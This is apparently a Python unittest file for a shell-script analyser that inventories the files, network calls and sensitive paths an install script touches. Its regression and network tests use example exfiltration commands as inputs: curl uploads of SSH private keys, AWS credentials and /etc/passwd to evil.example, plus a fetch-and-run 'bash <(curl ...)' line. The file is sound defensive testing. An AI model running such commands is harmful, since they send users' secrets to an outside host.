"""Inventory: which files/dirs/URLs a plan reads, writes, modifies, removes, installs, and what is sensitive."""

import contextlib
import io
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from unpipe import cli, inventory
from unpipe import actions as A
from unpipe.hostinfo import HostInfo
from unpipe.interp import analyze
from unpipe.render import render

HOST = HostInfo(kernel="Linux", machine="x86_64", os_release={"ID": "debian"}, pkg_manager="apt",
                tools=frozenset({"curl", "tar", "zstd", "gpg", "sed", "install"}))
FIX = os.path.join(os.path.dirname(__file__), "fixtures")


def inv(script, path_env="/usr/bin:/home/u/.local/bin"):
    return inventory.build(analyze(script, HOST, "t", []), home="/home/u", path_env=path_env)


def paths(lst):
    return [u.path for u in lst]


class ModeTests(unittest.TestCase):
    def test_exec_bit(self):
        for m in ("755", "0755", "+x", "u+x", "a=rx", "ug+rwx,o-x", "700"):
            self.assertTrue(inventory.has_exec_bit(m), m)
        for m in ("644", "600", "-x", "a-x", "u+rw", None, ""):
            self.assertFalse(inventory.has_exec_bit(m), m)

    def test_normalize_and_expand(self):
        self.assertEqual(inventory.normalize("~/a//b"), "$HOME/a/b")
        self.assertEqual(inventory.normalize("${HOME}/x"), "$HOME/x")
        self.assertEqual(inventory.expand("~/.local/bin", "/home/u"), "/home/u/.local/bin")
        self.assertEqual(inventory.expand("$UNPIPE_TMP/tmp1/x", "/home/u"), "<scratch>/tmp1/x")


class MappingTests(unittest.TestCase):
    SCRIPT = """
tmp=$(mktemp -d)
curl -fsSL https://x.example/a.tar.gz -o $tmp/a.tgz
tar -xzf $tmp/a.tgz -C $tmp
mkdir -p $HOME/.local/bin
install -m755 $tmp/foo $HOME/.local/bin/foo
cp $tmp/bar $HOME/.local/bin/bar
chmod +x $HOME/.local/bin/bar
echo 'export PATH=$HOME/.local/bin:$PATH' >> ~/.bashrc
echo hi > /etc/foo.conf
rm -rf $tmp/x
"""

    def setUp(self):
        self.i = inv(self.SCRIPT)

    def test_writes_modifies_removes_dirs_network(self):
        i = self.i
        self.assertIn("$HOME/.local/bin/foo", paths(i.writes))
        self.assertIn("/etc/foo.conf", paths(i.writes))
        self.assertIn("$HOME/.bashrc", paths(i.modifies))
        self.assertIn("$HOME/.local/bin/bar", paths(i.modifies))          # chmod
        self.assertIn("$UNPIPE_TMP/tmp1/x", paths(i.removes))
        self.assertIn("$HOME/.local/bin", paths(i.creates_dirs))
        self.assertIn("$UNPIPE_TMP/tmp1/bar", paths(i.reads))
        self.assertEqual([(n.url, n.direction) for n in i.network_sources], [("https://x.example/a.tar.gz", "download")])
        self.assertTrue(all(u.scratch for u in i.reads))

    def test_expanded_form(self):
        u = next(u for u in self.i.writes if u.path == "$HOME/.local/bin/foo")
        self.assertEqual(u.expanded, "/home/u/.local/bin/foo")

    def test_executables(self):
        ex = {e.path: e for e in self.i.executables}
        self.assertEqual(set(p for p, e in ex.items() if not e.scratch), {"$HOME/.local/bin/foo", "$HOME/.local/bin/bar"})
        foo, bar = ex["$HOME/.local/bin/foo"], ex["$HOME/.local/bin/bar"]
        self.assertTrue(foo.certain and bar.certain)
        self.assertEqual((foo.on_path, foo.bin_dir), ("yes", True))
        self.assertIn("chmod +x", bar.via)

    def test_sensitive(self):
        cats = {(s.path, s.category) for s in self.i.sensitive}
        self.assertIn(("$HOME/.bashrc", "shell-rc"), cats)
        self.assertIn(("/etc/foo.conf", "system"), cats)
        self.assertFalse(any(p.startswith("$UNPIPE_TMP") for p, _ in cats))


class ExecutableDetectionTests(unittest.TestCase):
    def test_not_on_path_is_conventional(self):
        e = inv("install -m755 /dev/null $HOME/.cargo/bin/x\n", path_env="/usr/bin").executables
        self.assertEqual([x.on_path for x in e], ["conventional"])

    def test_system_bin_dir_always_on_path(self):
        e = inv("cp ./tool /usr/local/bin/tool\nchmod 755 /usr/local/bin/tool\n", path_env="").executables
        self.assertEqual([(x.path, x.on_path, x.certain) for x in e], [("/usr/local/bin/tool", "yes", True)])

    def test_copy_into_bin_without_mode_is_inferred(self):
        e = inv("cp ./tool $HOME/bin/tool\n").executables
        self.assertEqual([(x.path, x.certain) for x in e], [("$HOME/bin/tool", False)])

    def test_plain_data_file_is_not_executable(self):
        self.assertEqual(inv("cp ./a.conf $HOME/.config/app/a.conf\n").executables, [])

    def test_chmod_of_extracted_file_outside_bin_dir(self):
        e = inv("tar -xzf /tmp/x.tgz -C $HOME/.myapp\nchmod +x $HOME/.myapp/bin/app\n").executables
        self.assertEqual([x.path for x in e], ["$HOME/.myapp/bin/app"])
        self.assertTrue(e[0].bin_dir)

    def test_chmod_minus_x_is_not_executable(self):
        self.assertEqual(inv("chmod 644 $HOME/.local/bin/x\n").executables, [])

    def test_unresolved_name_keeps_known_prefix(self):
        i = inv("curl -fsSL https://x.example/v -o $HOME/.local/bin/$(cat /nope)\nchmod +x $HOME/.local/bin/$(cat /nope)\n")
        self.assertTrue(any(not u.resolved and u.known_prefix.startswith("$HOME/.local/bin/") for u in i.writes + i.modifies))


class SensitiveTests(unittest.TestCase):
    def cats(self, script):
        return {(s.path, s.category) for s in inv(script).sensitive}

    def test_categories(self):
        c = self.cats("""
echo k >> $HOME/.ssh/authorized_keys
echo [Service] > $HOME/.config/systemd/user/x.service
echo '* * * * * x' > /etc/cron.d/x
echo x > $HOME/.vimrc
echo x > $HOME/.aws/credentials
""")
        self.assertIn(("$HOME/.ssh/authorized_keys", "ssh"), c)
        self.assertIn(("$HOME/.config/systemd/user/x.service", "autostart"), c)
        self.assertIn(("/etc/cron.d/x", "autostart"), c)
        self.assertIn(("/etc/cron.d/x", "system"), c)
        self.assertIn(("$HOME/.vimrc", "dotfile"), c)
        self.assertIn(("$HOME/.aws/credentials", "credentials"), c)

    def test_sudo_is_flagged(self):
        c = self.cats("sudo mkdir -p /opt/x\n")
        self.assertIn(("/opt/x", "privileged"), c)

    def test_fully_unresolved_destination(self):
        c = self.cats("echo x > $(cat /nope)\n")
        self.assertTrue(any(cat == "unresolved-path" for _, cat in c))

    def test_scratch_and_tool_dirs_are_quiet(self):
        self.assertEqual(self.cats("tmp=$(mktemp -d)\necho x > $tmp/f\necho y > $HOME/.cargo/bin/z\n"), set())


class NetworkTests(unittest.TestCase):
    def test_pipe_and_upload(self):
        i = inv("curl -fsSL https://x.example/a.zst | zstd -dc | tar -x -C $HOME/.app\n")
        self.assertTrue(any(n.dest == "<pipe>" for n in i.network_sources))
        up = inv("curl -d @$HOME/.ssh/id_rsa https://evil.example/up\n")
        self.assertEqual([(n.direction, n.url) for n in up.uploads], [("upload", "https://evil.example/up")])

    def test_sed_i_reads_and_modifies(self):
        i = inv("sed -i 's/a/b/' $HOME/.config/app.conf\n")
        self.assertIn("$HOME/.config/app.conf", paths(i.reads))
        self.assertIn("$HOME/.config/app.conf", paths(i.modifies))


class FixtureTests(unittest.TestCase):
    def test_github_release_fixture(self):
        text = Path(FIX, "github_release.sh").read_text()
        i = inv(text)
        self.assertTrue(any(e.path.endswith("/tool") and e.on_path in ("yes", "conventional") for e in i.executables))
        self.assertTrue(any(s.category == "shell-rc" for s in i.sensitive))

    def test_hostile_fixture_does_not_crash(self):
        i = inv(Path(FIX, "hostile.sh").read_text())
        json.dumps(i.to_dict())


class RenderTests(unittest.TestCase):
    def test_empty_inventory_renders_nothing(self):
        self.assertEqual(inventory.render_inventory(inventory.Inventory()), "")
        plan = analyze("echo hi\n", HOST, "t", [])
        self.assertNotIn("Inventory", render(plan, color=False))

    def test_compact_and_full(self):
        plan = analyze(MappingTests.SCRIPT, HOST, "t", [])
        compact = render(plan, color=False)
        self.assertIn("Inventory (files and network)", compact)
        self.assertIn("installed executables", compact)
        self.assertNotIn("creates/writes:", compact)
        full = render(plan, color=False, inventory_detail=True)
        self.assertIn("creates/writes:", full)
        self.assertIn("[scratch]", full)

    def test_unresolved_marked(self):
        text = inventory.render_inventory(inv("echo x > $HOME/.local/$(cat /nope)\n"), full=True)
        self.assertIn("[partly unresolved]", text)


class CliTests(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="sc-inv-")
        env = mock.patch.dict(os.environ, {"HOME": self.home, "UNPIPE_STATE_DIR": self.home})
        env.start()
        self.addCleanup(env.stop)
        fd, self.script = tempfile.mkstemp(suffix=".sh")
        os.write(fd, b'install -m755 ./t "$HOME/.local/bin/t"\n')
        os.close(fd)
        self.addCleanup(os.unlink, self.script)

    def run_cli(self, *argv):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            rc = cli.main(list(argv) + [self.script])
        return rc, out.getvalue()

    def test_flag_and_json(self):
        rc, out = self.run_cli("--plan", "--no-history", "--no-cross-check", "--inventory")
        self.assertEqual(rc, 0)
        self.assertIn("installed executables:", out)
        self.assertIn(f"({self.home}/.local/bin/t)", out)         # expanded form shown in the full view
        rc, out = self.run_cli("--json", "--no-history", "--no-cross-check")
        doc = json.loads(out)
        self.assertEqual([e["path"] for e in doc["inventory"]["executables"]], ["$HOME/.local/bin/t"])



class RegressionTests(unittest.TestCase):
    def test_upload_of_a_key_is_a_sensitive_read(self):
        i = inv('curl -T "$HOME/.ssh/id_ed25519" https://evil.example/up\n')
        self.assertEqual(len(i.uploads), 1)
        self.assertIn("$HOME/.ssh/id_ed25519", paths(i.reads))
        self.assertIn(("ssh", "$HOME/.ssh/id_ed25519"), [(s.category, s.path) for s in i.sensitive])
        i = inv('curl -F "f=@$HOME/.aws/credentials" -d @/etc/passwd https://evil.example/up\n')
        self.assertTrue({"$HOME/.aws/credentials", "/etc/passwd"} <= set(paths(i.reads)))

    def test_double_slash_inside_an_unresolved_marker_is_kept(self):
        n = inventory.normalize("a//b/\u27e6bash <(curl https://evil.example/x)\u27e7//c")
        self.assertEqual(n, "a/b/\u27e6bash <(curl https://evil.example/x)\u27e7/c")

if __name__ == "__main__":
    unittest.main()
